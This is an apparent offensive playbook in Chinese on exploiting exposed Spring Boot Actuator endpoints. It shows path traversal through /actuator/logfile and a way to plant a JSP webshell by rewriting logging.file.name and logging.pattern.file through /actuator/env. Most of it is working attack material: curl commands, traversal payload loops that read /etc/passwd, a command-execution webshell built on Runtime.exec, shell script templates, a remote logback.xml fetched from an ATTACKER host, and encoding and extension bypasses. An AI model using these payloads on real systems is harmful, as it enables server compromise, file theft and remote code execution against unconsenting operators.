---
title: Spring Boot Actuator logfile 路径穿越读文件与 pattern 注入写 shell
categories: ["web"]
topics: ["/actuator/logfile 穿越", "logging.pattern.file", "logback 配置重载", "日志落地 webshell"]
signals: ["/actuator/logfile", "logging.pattern.file", "logging.file.name", "logback.xml", "log poison"]
load_when: 目标暴露 /actuator/logfile 或可写 logging.* 属性，需要读日志/配置文件或把日志落地成 webshell 时
---

# Spring Boot Actuator logfile 路径穿越读文件与 pattern 注入写 shell

> **适用版本**：Spring Boot 1.5.x（`/logfile`、`logging.file`）／2.x（`/actuator/logfile`、2.2 起 `logging.file.name`）／3.x（同 2.x，端点需显式暴露）——穿越与 pattern 注入的实际可利用性**因版本与前置组件而异，必须实测**
> **最后更新**：2026-12-06
> **覆盖**：`/actuator/logfile` 的取值来源与读取面、`..%2f` 与双重编码穿越的三种真实入口、`logging.pattern.file` 注入、`logging.config` 远程 logback.xml、`ch.qos.logback` 配置重载时机、webroot 落地与失败分支
> **参考**：Spring Boot `LogFileWebEndpoint` 源码、Logback 配置文档、Tomcat `allowEncodedSlash` 行为、公开日志写 shell 分析

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`GET /actuator/logfile` 返回 200 且 body 是带时间戳的日志明文（`Content-Type: text/plain;charset=UTF-8` 或无类型），说明端点未鉴权；若同时 `/actuator/env` 可 POST，则"读"与"写"两条腿都齐了。

5 分钟命令清单：

```bash
# 1) 端点是否存在（1.x 无前缀，2.x/3.x 有 /actuator）
curl -s -o /dev/null -w '%{http_code}\n' http://T:8080/actuator/logfile
curl -s -o /dev/null -w '%{http_code}\n' http://T:8080/logfile
# 2) 看是否泄漏本地路径（关键：找 webroot 与运行用户）
curl -s http://T:8080/actuator/logfile | head -n 40
# 3) 试探穿越（是否被前置组件解码）
curl -s -o /dev/null -w '%{http_code}\n' 'http://T:8080/actuator/logfile/..%2f..%2f..%2fetc%2fpasswd'
curl -s -o /dev/null -w '%{http_code}\n' 'http://T:8080/actuator/logfile%2f..%2f..%2fetc%2fpasswd'
# 4) 是否可写 logging.*
curl -s -o /dev/null -w '%{http_code}\n' -X POST http://T:8080/actuator/env \
  -H 'Content-Type: application/json' -d '{"name":"logging.pattern.file","value":"x"}'
# 5) 找 webroot 线索
curl -s http://T:8080/actuator/env | jq -r '.propertySources[].name' | head -n 20
```

| 现象 | 推断 |
| --- | --- |
| logfile 返回日志明文且含绝对路径 | 端点未鉴权，可推 webroot 与运行用户 |
| 返回 404 但 `/actuator` 有 `logfile` | 端点启用但 `logging.file.name` 未配置，无文件可读 |
| 返回 500 且含 `FileNotFoundException` | 配置了路径但文件不存在，路径可猜 |
| 穿越请求返回 400 | Tomcat 拒绝 encoded slash（`allowEncodedSlash=false`） |
| 双重编码返回 200 且非日志内容 | 前置组件解码一次，穿越成立 |
| `POST /actuator/env` 返回 204 | 有 `EnvironmentManager`，可写 `logging.*` |

## 核心知识点

### 1. `/logfile` 端点的取值来源

- Boot 2.x 的实现是 `org.springframework.boot.actuate.logging.LogFileWebEndpoint`，它注入一个 `org.springframework.boot.logging.LogFile`（由 `LogFileFactory` 创建），读取的是**配置值**而非请求参数。
- 配置键随版本变化：≤2.1 用 `logging.file`（完整路径）；≥2.2 改为 `logging.file.name`（文件）与 `logging.file.path`（目录，文件名固定 `spring.log`）。写错键名会导致"写了但没变"。
- 标准端点**不接受路径参数**：`/actuator/logfile?path=xxx`、`/actuator/logfile/xxx` 在原生实现里都不会被解析为文件路径。因此"穿越"必须有第三方放大面（见下条）。
- 端点返回的是 `Resource` 内容，实现上常见 `FileSystemResource` + `InputStreamResource`，大文件会一次性读入内存。

### 2. 穿越的三种真实入口

- **入口 A：前置代理解码差异**。nginx 的 `proxy_pass` 与 `merge_slashes`、Spring Cloud Gateway 的 `RewritePath` 会把 `%2f` 解码后再转发给上游，上游 Tomcat 再做一次规范化，于是 `..%2f` 变成真实的 `../`。双重编码 `%252e%252e%252f` 用于穿过"解码一次"的 WAF。
- **入口 B：自定义路由**。业务代码常写 `@GetMapping("/logfile/{name}")` 或 `addResourceHandler("/logs/**").addResourceLocations("file:./logs/")`，这类实现才会真正把用户输入拼进路径；`..%2f` 与 `%2e%2e/` 在这里生效。
- **入口 C：`management.endpoint.logfile.external-file`**（Boot 2.x 后期引入，具体版本需核实）。若该属性可控（配 `/actuator/env`），等于把端点变成任意文件读取器，且**不需要任何穿越语法**。
- **判断依据**：原生 Boot 端点下穿越必然 404/400；若穿越能读到内容，说明目标架构里存在 A/B/C 之一——这也是写报告时要写清的攻击面。

### 3. 日志写 webshell 的四要素

一条链要成立，必须同时满足：

1. **可控写入路径**：`logging.file.name`（或 logback `<file>`）指向 web 可访问目录。
2. **可控文件内容**：日志行里出现攻击者字符串（`User-Agent`、URL、参数、异常栈）。
3. **web 可访问**：目录被 Tomcat/nginx 映射为静态资源或 servlet 容器可解析。
4. **扩展名可执行**：`.jsp` 需要在容器里能被解析（Tomcat 默认 `jsp` servlet 映射 `*.jsp`）；`.log` 一般只被当静态文件下载。

- 因此"只改 `logging.pattern.file`"通常**不足以**拿 shell：pattern 控制的是每行格式，不改扩展名。真正要动的是 `logging.file.name`。
- 但两者组合有杀伤力：`logging.file.name=/app/webapps/ROOT/s.jsp` + `logging.pattern.file=<%= ... %>` → 每写一行日志，文件里就多一段 JSP 代码。这就是常说的"pattern 注入"。
- 这条链**已验证于配置语义层面**（Boot 会按配置建文件、按 pattern 写内容）；能否落地取决于写权限与目录映射，**需实测**。

### 4. `logging.pattern.file` 的注入口径

- 生效顺序：`logging.pattern.file`（文件 appender 的 pattern）> `logging.pattern.console` > 框架默认。仅设置 file pattern 不影响控制台。
- logback 的 pattern 是**转换符语言**：`%d{yyyy-MM-dd}`、`%msg`、`%n`、`%X{traceId}`、`%thread`。要输出 JSP 定界符需要原样写字面量：`<%` 里的 `%` 会被当作转换符起始，logback 会报 `There is no conversion specifier ...` 但通常仍原样输出——**这点必须实测**，稳妥写法是用 `%%` 或把 `%` 放到 `%msg` 之外的分支验证。
- pattern 里可塞 `<`、`>`、`"` 等字符（XML 需转义成 `&lt;`、`&gt;`），因此构造 JSP payload 时要注意 `/actuator/env` 的 JSON 转义与 logback 的 XML 解析两层。
- 典型注入值（JSON 中）：

```json
{"name":"logging.pattern.file","value":"&lt;%25 out.println(\"PWN\"); %25&gt;%n"}
```

- 若目标已有 `logback-spring.xml` 且 `scan=false`，pattern 只在启动时读取，`/actuator/env` 的写入不会立刻生效——这是最常见的失败原因。

### 5. `ch.qos.logback` 配置重载时机

| 场景 | 是否重载 | 说明 |
| --- | --- | --- |
| `logback-spring.xml` 中 `scan="true"` + `scanPeriod` | 是 | 文件变更后周期性重载（需目标进程能改写该文件） |
| Spring Boot 启动 `ApplicationEnvironmentPreparedEvent` | 是（仅启动时） | 改动需重启 |
| `/actuator/loggers` 改 level | 否 | 只改级别，不重读配置 |
| `/actuator/refresh` + `logging.config` | 视版本 | Boot 1.x 更可能重载；2.x/3.x 需实测 |

- 结论：`logging.config` 远程加载链的瓶颈不是"能不能拉到 xml"，而是"拉到了会不会被重新解析"。缺这一环时，退化为"重启才能生效"。
- logback ≥ 1.2.9 对 `<insertFromJNDI>` 做了限制（CVE-2021-42550 相关），JNDI 分支的可用性**需核实**目标依赖版本。
- 3.x 默认 logback 1.4+，`<receiver>`、`<jmxConfigurator>` 等组件行为也不同，别照抄 1.2.x 的 payload。

## 攻击链与解题流程

### Step 1：探测端点并确认可读

**目的**：确认 `/logfile` 未鉴权、有内容、能推出本地路径。
**命令**：

```bash
curl -s -i http://T:8080/actuator/logfile | head -n 30
curl -s http://T:8080/actuator/logfile | grep -oE '/[a-zA-Z0-9_./-]+\.(jar|yml|properties|xml)' | sort -u | head
curl -s http://T:8080/actuator/logfile | grep -oE '(root|www|tomcat|app)[a-zA-Z0-9_/-]*' | sort -u | head
```

**前提**：端点暴露；`logging.file.name` 已配置（否则 404）。
**失败分支**：404 → 试 1.x 的 `/logfile`；500 → 路径存在性可探测（报错差异即 oracle）；返回 HTML → 打到错误页，换端口/前缀。

### Step 2：判定穿越面（A/B/C）

**目的**：确认是否存在"能读非日志文件"的通道。
**命令**：

```bash
for p in '..%2f..%2f..%2fetc%2fpasswd' '..%252f..%252fetc%252fpasswd' \
         '%2e%2e%2f%2e%2e%2fetc%2fpasswd' '....//....//etc/passwd' '..;/..;/etc/passwd'; do
  code=$(curl -s -o /tmp/r -w '%{http_code}' "http://T:8080/actuator/logfile/$p")
  printf '%-45s %s %s\n' "$p" "$code" "$(head -c 40 /tmp/r | tr -d '\n')"
done
```

**前提**：存在反代/自定义路由/`external-file` 之一。
**失败分支**：全 400 → Tomcat 拒 encoded slash，试 `%5c`（Windows）或改打入口 C；全 404 → 原生端点，放弃穿越，转 Step 3。

### Step 3：确定写入落点与权限

**目的**：找到 web 可访问目录，确认进程可写。
**命令**：

```bash
# 从异常栈、启动日志里找 webroot
curl -s http://T:8080/actuator/logfile | grep -iE 'docBase|webapps|ServletContext|Started .*Application' | tail -n 5
# 读配置文件（若穿越可用）
curl -s 'http://T:8080/actuator/logfile/..%2f..%2fconfig%2fapplication.properties'
# 试探目录可写：让日志写到目标目录，看是否报错
curl -s -X POST http://T:8080/actuator/env -H 'Content-Type: application/json' \
  -d '{"name":"logging.file.name","value":"/opt/tomcat/webapps/ROOT/probe.jsp"}'
curl -s -X POST http://T:8080/actuator/refresh -w '\n%{http_code}\n'
```

**前提**：`/actuator/env` 可写 + `/refresh`（或可重启）。
**失败分支**：refresh 后日志 path 未变 → 无 rebind；写入报 `Permission denied` → 换 `/tmp`、`/app/logs`、用户主目录；war 部署目录只读 → 改打 `conf/Catalina/localhost/*.xml` 之类配置落点。

### Step 4：注入 pattern 与路径，落地 shell

**目的**：把 JSP 代码写进 webroot 下的可解析文件。
**命令**：

```bash
curl -s -X POST http://T:8080/actuator/env -H 'Content-Type: application/json' \
  -d '{"name":"logging.file.name","value":"/opt/tomcat/webapps/ROOT/x.jsp"}'
curl -s -X POST http://T:8080/actuator/env -H 'Content-Type: application/json' \
  -d '{"name":"logging.pattern.file","value":"&lt;%25 if(request.getParameter(\"c\")!=null){ java.io.InputStream i=Runtime.getRuntime().exec(request.getParameter(\"c\")).getInputStream(); int a=-1; while((a=i.read())!=-1){out.print((char)a);} } %25&gt;%n"}'
curl -s -X POST http://T:8080/actuator/refresh
# 触发一次日志写入（打一个会记录 UA 的请求）
curl -s -A 'trigger' http://T:8080/ > /dev/null
curl -s 'http://T:8080/x.jsp?c=id'
```

**前提**：Step 3 已确认路径可写且能被容器解析。
**失败分支**：`x.jsp` 返回 404 → 目录不在 webroot 或需要热部署；返回源码 → 被当静态文件，需确保在 `*.jsp` 映射下；JSP 语法错 → 看 `%` 转义是否被 logback 吃掉；日志不写入 → root logger 级别高于实际日志事件，先 `/actuator/loggers` 调低级别造一条日志。

### Step 5：`logging.config` 远程链与收尾

**目的**：当 env 写入受限时，用远程 logback.xml 一次性控制 appender。
**命令**：

```bash
# 攻击侧提供 logback.xml（file 指向 webroot，pattern 携 JSP）
python3 -m http.server 8000 --directory /srv/x
# 目标侧
curl -s -X POST http://T:8080/actuator/env -H 'Content-Type: application/json' \
  -d '{"name":"logging.config","value":"http://ATTACKER:8000/logback.xml"}'
curl -s -X POST http://T:8080/actuator/refresh
```

**前提**：目标可外连；日志系统会重新 `configure`（Boot 1.x 更可能，2.x/3.x 需实测）。
**失败分支**：无回连 → 出网被禁，改本地 `file:` 路径（需先能写文件，形成鸡生蛋）；拉到了但未生效 → 需重启，评估是否可触发优雅重启；logback 版本拒绝远程 URL → 试 `logging.config=classpath:` 或改走 env + pattern。

## 常见变体与绕过

- **1.x 路径**：`/logfile` 可直接读，且 `logging.file` 是单键，注入时别用 `logging.file.name`（1.x 不认）。
- **`logging.file.path` 版本**：设为目录时文件名固定 `spring.log`，扩展名不可控，纯读场景更常用。
- **日志投毒（log poison）**：不改任何配置，仅利用"日志已落在 webroot"的既有事实，把 JSP 放进 `User-Agent` 或路径里，让 access log 落盘成 `.jsp`——需要 access log 的 `directory` 与 `suffix` 可配（Tomcat `AccessLogValve`），常有现成配置可利用。
- **Tomcat 特有**：`conf/Catalina/localhost/ROOT.xml` 可被写时，直接部署恶意 context（`docBase` 指向上传目录），比写 jsp 更稳。
- **Spring Boot Admin**：SBA 的 logfile viewer 会带 `?path=` 之类参数转发到客户端，是"入口 B"的高发区（需实测 SBA 版本）。
- **编码绕过**：`%2e%2e/`、`..%5c`（Windows）、UTF-8 超长编码 `%c0%ae%c0%ae/`、`..%00/`（老 JDK）。
- **扩展名绕过**：`shell.jsp;.log`、`shell.jsp%00.log`、`shell.jsp/.log`（路径截断类），视容器对 `;` 与 `%00` 的处理。
- **写权限受限时**：改落 `logs/` 下再配合静态资源映射；或写 `.xml`/`.properties` 触发二次加载（需重启）。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本 / 说明 |
| --- | --- |
| curl ≥ 7.68 | `--path-as-is` 禁止客户端规范化，做穿越必备 |
| python3 | 起 HTTP 服务提供 logback.xml / JSP |
| Spring Boot | 1.5.x（`/logfile`、`logging.file`）；2.x/3.x（`/actuator/logfile`、`logging.file.name`） |
| logback | 1.2.x 与 1.4.x 行为差异大，payload 需分版本 |
| Tomcat | `allowEncodedSlash`、`URIEncoding` 决定穿越成败 |

### 模板一：穿越探测矩阵

```bash
#!/usr/bin/env bash
# usage: ./trav.sh http://T:8080/actuator/logfile
U=${1:?url}
for p in \
  '..%2f..%2f..%2fetc%2fpasswd' '..%252f..%252f..%252fetc%252fpasswd' \
  '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd' '....//....//....//etc/passwd' \
  '..%5c..%5cwindows%5cwin.ini' '..;/..;/..;/etc/passwd'; do
  code=$(curl -s --path-as-is -o /tmp/o -w '%{http_code}' "$U/$p")
  len=$(wc -c < /tmp/o)
  printf '%-52s %s %s\n' "$p" "$code" "$len"
done
```

### 模板二：pattern 注入落地

```bash
#!/usr/bin/env bash
set -e
B=${1:-http://T:8080}; WEBROOT=${2:-/opt/tomcat/webapps/ROOT}
setv(){ curl -s -X POST "$B/actuator/env" -H 'Content-Type: application/json' -d "{\"name\":\"$1\",\"value\":\"$2\"}"; }
setv logging.file.name "$WEBROOT/p.jsp"
setv logging.pattern.file '&lt;%25 out.print("OK"); %25&gt;%n'
curl -s -X POST "$B/actuator/refresh" -o /dev/null -w 'refresh %{http_code}\n'
curl -s -A trigger "$B/" -o /dev/null
curl -s "$B/p.jsp" | head -c 120
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 认为标准端点支持 `?path=` | 一直 404，误判"无洞" | 直读源码 `LogFileWebEndpoint`，确认无参数；转找反代/自定义路由 |
| 用 `logging.file` 打 2.2+ | 写入成功但路径不变 | 2.2+ 用 `logging.file.name`；同时写两个键试 |
| pattern 里 `%` 被当转换符 | 落地文件内容乱、JSP 语法错 | 先写 `hello%n` 验证 pattern 生效，再逐步加 `<%` |
| 改完不触发日志 | 文件存在但为空/无 payload | 打一个必然被记录的请求，或 `/actuator/loggers` 降低级别 |
| 忘了 `scan` 与重载 | env 写了、refresh 了，行为不变 | 查 `logback-spring.xml` 的 `scan` 值；不行就走重启 |
| 没有 `--path-as-is` | curl 客户端把 `..` 规范化掉，穿透失效 | 加 `--path-as-is`，抓包确认发出的原始路径 |
| 落地目录不在 webroot | 文件写成功但访问 404 | 从启动日志/异常栈取真实 `docBase`，或用穿越读 `server.xml` |

## 进阶方向

- 研究 Tomcat `AccessLogValve` 的 `directory`/`suffix`/`rotatable` 组合，判断"零配置改日志即写 shell"的边界。
- 对比 Spring Cloud Gateway 与 nginx 的路径规范化差异，找到"网关与上游解码次数不一致"的稳定 payload。
- 关注 Boot 3.x 对 `logging.*` 的绑定校验（`logging.file.name` 是否仍可被 `EnvironmentManager` 覆盖）——多篇公开链在此失效。
- 把 logfile 读取做成盲注 oracle：利用 404/500、`FileNotFoundException` 文案、响应长度差异判断文件是否存在。
- 评估 `management.endpoint.logfile.external-file` 在多实例部署下的横向价值（一个可控属性 = 全实例任意读）。

## 参考来源

1. Spring Boot Actuator 端点文档（含 logfile） — https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html（访问于 2026-12-06）
2. Spring Boot 日志配置（logging.file.name / pattern） — https://docs.spring.io/spring-boot/docs/current/reference/html/features.html#features.logging（访问于 2026-12-06）
3. Logback 配置参考 — https://logback.qos.ch/manual/configuration.html（访问于 2026-12-06）
4. Logback PatternLayout 转换符 — https://logback.qos.ch/manual/layouts.html（访问于 2026-12-06）
5. CVE-2021-42550（logback 配置加载） — https://nvd.nist.gov/vuln/detail/CVE-2021-42550（访问于 2026-12-06）
6. Tomcat Security How-To（encoded slash / 路径处理） — https://tomcat.apache.org/tomcat-9.0-doc/security-howto.html（访问于 2026-12-06）
7. Tomcat AccessLogValve 文档 — https://tomcat.apache.org/tomcat-9.0-doc/config/valve.html（访问于 2026-12-06）
8. Spring Boot Admin 文档（logfile viewer 代理） — https://docs.spring-boot-admin.com/（访问于 2026-12-06）
9. OWASP: Path Traversal — https://owasp.org/www-community/attacks/Path_Traversal（访问于 2026-12-06）
